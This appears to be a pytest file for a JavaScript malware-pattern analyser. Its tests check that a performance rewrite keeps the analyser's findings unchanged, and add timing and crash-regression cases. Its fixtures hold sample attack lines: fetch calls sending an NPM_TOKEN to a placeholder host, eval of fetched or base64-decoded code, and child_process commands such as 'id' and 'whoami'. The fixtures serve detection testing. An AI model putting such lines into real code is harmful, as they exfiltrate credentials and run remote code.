"""Stage 3 speed-up (2026-12-25): one file's readers share their walks of its tree and one
index of its words (`lang.memo`, `lang.cursor.joint_matches`, `lang.words`), with the same
output as before.

The fix-and-review loop (745c67f) made `analyse_source` 2.3x slower than 2359a3a: a search of
the whole text per function name (`at_load._Mentions`) and a dozen walks of the tree per file.
The equivalence tests pin that the shared readings give what each reader computed alone; the
timed tests use crafted inputs measured at 745c67f on this 2-CPU VM, with loose bounds.
"""

from __future__ import annotations

import re
import time
from collections.abc import Callable
from contextlib import nullcontext

import pytest
import tree_sitter as ts

from kitsunox.lang import at_load, cursor
from kitsunox.lang.at_load import _BOUND_NODES, _EDGE, _HIT_COST, _Mentions
from kitsunox.lang.javascript import TOO_OPEN_UNREAD, _language, _parser, analyse_source
from kitsunox.lang.memo import file_scope, in_scope, per_file
from kitsunox.lang.words import word_index


def timed[T](call: Callable[[], T], limit: float) -> T:
    start = time.process_time()
    out = call()
    assert time.process_time() - start < limit
    return out


def _root(source: bytes, grammar: str = "javascript") -> ts.Node:
    return _parser(grammar)[0].parse(source).root_node


class _OldSearch:
    """`_Mentions._search` as it was at 745c67f: one regex per name over the root's text."""

    def __init__(self, root: ts.Node) -> None:
        self.root = root
        self.searched = 0

    def __call__(self, name: str) -> list[int] | None:
        source, raw, base = self.root.text or b"", name.encode(), self.root.start_byte
        self.searched += len(source)
        if self.searched > at_load.MAX_SEARCH_BYTES or not raw:
            return None
        word = re.compile(rb"(?<![" + _EDGE + rb"])" + re.escape(raw) + rb"(?![" + _EDGE + rb"])")
        found: list[int] = []
        for count, match in enumerate(word.finditer(source)):
            self.searched += _HIT_COST
            if count >= at_load.MAX_RAW_HITS:
                return None
            found.append(base + match.start())
        return found


SOURCES = (
    b"function go() {}\nsetTimeout(go); go(); const go2 = go; $go.go(go_, ggo, go$);\n",
    b"\n\n   \t// leading space moves the root\nfunction a() {}\nlet b = a; a.call(b); xa(a1);\n",
    "const caf\u00e9 = 1; \u00e9go(go); go\u00e9 + go; var \u00b5 = caf\u00e9;\n".encode(),
    b"x.$ = $; $$($); _(_, __); a0(a0a); 9a; a9;\n",
    b"\xef\xbb\xbfvar s = 'go go'; /* go */ go`go${go}`;\n",
)
NAMES = ("go", "go2", "a", "b", "a0", "$", "$$", "_", "__", "caf\u00e9", "\u00e9go", "\u00b5",
         "s", "missing", "", "go go", "x.$")  # fmt: skip


@pytest.mark.parametrize("source", SOURCES)
def test_mentions_from_the_word_index_are_the_searched_ones(source: bytes) -> None:
    root = _root(source)
    for scoped in (False, True):
        mentions, old = _Mentions(root), _OldSearch(root)
        with file_scope() if scoped else nullcontext():
            for name in NAMES:
                new = mentions._search(name)
                assert (list(new) if new is not None else None) == old(name), name
                assert mentions._searched == old.searched
        nodes = _Mentions(root)("go", _BOUND_NODES)
        assert nodes is not None and all(n.text == b"go" for n in nodes)


def test_the_search_caps_give_none_where_they_did(monkeypatch: pytest.MonkeyPatch) -> None:
    source = b"go(go, go, go); gone(go); function g() {} g(); g(); " * 3
    root = _root(source)
    monkeypatch.setattr(at_load, "MAX_RAW_HITS", 10)  # `go` is written 15 times, `g` 9
    mentions, old = _Mentions(root), _OldSearch(root)
    assert mentions._search("go") is None and old("go") is None
    assert list(mentions._search("g") or ()) == old("g")
    assert mentions._searched == old.searched
    # the bytes budget: the third name's search is over it, as is every later one
    monkeypatch.setattr(at_load, "MAX_SEARCH_BYTES", old.searched + 3 * len(source))
    for name in ("gone", "g", "go", "gone", "x"):
        new = mentions._search(name)
        assert (list(new) if new is not None else None) == old(name), name
        assert mentions._searched == old.searched


@pytest.mark.parametrize("grammar", ["javascript", "typescript", "tsx"])
@pytest.mark.parametrize(
    "source",
    [
        b'const cp = require("child_process"), os = require("os"); const run = cp.exec;\n'
        b"function f(c) { run(c); cp['spawn'](c); (0, eval)(atob(x)); os.hostname(); }\n"
        b'f("id"); new Function("a")(); process.env.TOKEN; fetch(u).then(eval); a + "b";\n'
        b"const { exec: e } = cp; e(`ls ${d}`); dns.resolveTxt(h); g.call(o, f);\n",
        b"import x from 'y'; export * from './z'; class A { m() { this.n(); } }\n" * 20,
        b"(((",
    ],
)
def test_a_joint_walk_gives_each_query_its_own_matches(source: bytes, grammar: str) -> None:
    language = _language(grammar)[0]
    joint = cursor._joint(language)
    assert joint is not None
    root = _root(source, grammar)

    def key(found: cursor.Matches) -> list[tuple[int, list[tuple[str, list[int]]]]]:
        return [(i, sorted((k, [n.id for n in v]) for k, v in m.items())) for i, m in found]

    for name, text in cursor._members().items():
        query = ts.Query(language, text)
        with file_scope():
            shared = cursor.joint_matches(name, query, root, language)
            assert key(shared) == key(cursor.cursor(query).matches(root)), name
            again = cursor.joint_matches(name, query, root, language)  # handed out or kept
            assert key(again) == key(shared)


def test_a_failed_joint_walk_leaves_each_reader_its_own(monkeypatch: pytest.MonkeyPatch) -> None:
    language = _language("javascript")[0]
    root = _root(b"os.hostname(); cp.exec('id');")
    monkeypatch.setattr(cursor, "_walk", lambda query, node: None)
    query = at_load._queries(language)[0]
    with file_scope():
        found = cursor.joint_matches("identity", query, root, language)
    assert [m["call"][0].text for _, m in found] == [b"os.hostname()"]


SAMPLE = (
    b'const os = require("os"), cp = require("child_process"), https = require("https");\n'
    b"function run(c) { cp.execSync(c); }\nrun('id'); setTimeout(run, 0, 'whoami');\n"
    b"https.get(process.env.URL + os.hostname(), (r) => r.on('data', (d) => eval(d)));\n"
    b"fetch('https://x.test', { body: process.env.NPM_TOKEN });\n"
    b"eval(atob('Y29uc29sZS5sb2coImhpIik7Y29uc29sZS5sb2coImhpIik7'));\n"
    b"cp.spawn(require('path').join(__dirname, 'bin', 'tool'));\n"
)


def test_the_output_is_the_same_with_and_without_shared_walks(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    shared = analyse_source(SAMPLE, "javascript")
    assert shared.run_commands and shared.remote_evals and shared.exfils
    assert shared.decoded_payloads and shared.program_uses and shared.identity_at_load
    monkeypatch.setattr(cursor, "MAX_JOINT_BYTES", 0)  # every reader walks alone
    assert analyse_source(SAMPLE, "javascript") == shared


def test_one_file_is_walked_once_by_the_readers_that_share_a_walk(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    walks: list[int] = []
    real = ts.QueryCursor

    class Counting:
        def __init__(self, query: ts.Query, *, match_limit: int) -> None:
            self.cursor = real(query, match_limit=match_limit)

        @property
        def did_exceed_match_limit(self) -> bool:
            return self.cursor.did_exceed_match_limit

        def set_max_start_depth(self, depth: int) -> None:
            self.cursor.set_max_start_depth(depth)

        def matches(self, node: ts.Node) -> cursor.Matches:
            if node.parent is None:
                walks.append(node.end_byte)
            return self.cursor.matches(node)

    monkeypatch.setattr(ts, "QueryCursor", Counting)
    analyse_source(SAMPLE, "javascript")
    # 745c67f walked this file's tree 25 times; now the joint walk, plus the queries a reader
    # asks of a few files only (`run_commands`' assignments, `program_uses`' values, ...)
    assert len(walks) <= 8, len(walks)


def test_per_file_values_are_shared_only_within_a_scope() -> None:
    built: list[int] = []

    def build() -> list[int]:
        built.append(1)
        return [len(built)]

    assert not in_scope()
    assert per_file("k", None, build) == [1] and per_file("k", None, build) == [2]
    with file_scope():
        assert in_scope()
        assert per_file("k", None, build) is per_file("k", None, build)
        with file_scope():  # a nested file (a decoded payload) has its own
            assert per_file("k", None, build) == [4]
        assert per_file("k", None, build) == [3]
    assert not in_scope()


def test_a_word_index_holds_the_offsets_of_each_word() -> None:
    index = word_index(b"a ab a$ a\xc3\xa9a a", 10)
    assert {k: list(v) for k, v in index.items()} == {
        b"a": [10, 18, 21, 23],
        b"ab": [12],
        b"a$": [15],
    }


# The shapes that were slow at 745c67f, CPU seconds measured on this VM.


def test_many_function_names_in_a_big_file_are_found_from_one_index() -> None:
    # 1,500 functions handed on by name in a 1.1 MB file: 21.0 s at 745c67f (a search of the
    # whole text per name, `_Mentions`), 0.27 s now
    functions = "".join(
        f"function f{i}(){{return os.hostname()+cp.execSync('id');}}\nsetTimeout(f{i});\n"
        for i in range(1500)
    )
    source = (
        "const os=require('os');const cp=require('child_process');\n"
        + functions
        + "var pad='"
        + "x" * 1_000_000
        + "';\n"
    ).encode()
    result = timed(lambda: analyse_source(source, "javascript"), 6.0)
    assert result.identity_at_load and result.run_commands and result.unread == ""


def test_a_wide_node_is_walked_once_for_the_joint_queries() -> None:
    # a template of 500,000 escapes (1 MB; a bundle of 2.4 MB held one of 816,790 children,
    # which made each walk of its tree 0.5 s): 3.2 s at 745c67f, 1.7 s now
    source = (
        b"const cp=require('child_process'), os=require('os');\ncp.exec('id'); os.hostname();\n"
        b"var t=`" + b"\\n" * 500_000 + b"`;\n"
    )
    result = timed(lambda: analyse_source(source, "javascript"), 10.0)
    assert result.commands_at_load and result.identity_at_load


# Review of decision 0055 (2026-12-30): a query with more than 65,535 open matches ended the
# process with a segmentation fault, in the joint walk (ten a link of a call chain) and in the
# `uses` query alone (three a link of a subscript chain). These end pytest at 34fc5ce.

LEAK = b";fetch('https://x.test/' + process.env.NPM_TOKEN);"


@pytest.mark.parametrize("padding", [0, 4_300_000])  # over 4 MB, only 34fc5ce crashed
def test_a_long_call_chain_is_read_by_each_query_alone(padding: int) -> None:
    source = b"x" + b".a()" * 7000 + LEAK + b"/*" + b"x" * padding + b"*/"
    result = analyse_source(source, "javascript")
    assert result.unread == "" and not result.parse_errors
    assert [use.detail for use in result.uses] == ["fetch"]


def test_a_joint_walk_over_its_limit_gives_the_same_output() -> None:
    chain = b"p" + b".then(function (a) { return b(a) })" * 300 + b";\n" + SAMPLE
    language = _language("javascript")[0]
    joint = cursor._joint(language)
    assert joint is not None and cursor._walk(joint[0], _root(chain)) is None
    assert cursor._walk(joint[0], _root(SAMPLE)) is not None
    limited = analyse_source(chain, "javascript")
    assert limited.run_commands and limited.remote_evals and limited.exfils
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(cursor, "MAX_JOINT_OPEN", cursor.MAX_OPEN_MATCHES)
        assert analyse_source(chain, "javascript") == limited


def test_a_file_one_query_cannot_follow_is_not_read_and_says_so() -> None:
    source = b"x" + b"[0]" * 22_000 + LEAK
    result = analyse_source(source, "javascript")
    assert result.unread == TOO_OPEN_UNREAD and result.parse_errors and result.uses == ()


def test_a_cursor_never_gives_part_of_what_it_found() -> None:
    query = _language("javascript")[1]
    root = _root(b"x" + b"[0]" * 100 + LEAK)
    assert cursor.Cursor(query, 400).matches(root)
    for walk in (cursor.Cursor(query, 200).matches, cursor.Cursor(query, 200).captures):
        with pytest.raises(cursor.TooManyOpenMatches):
            walk(root)
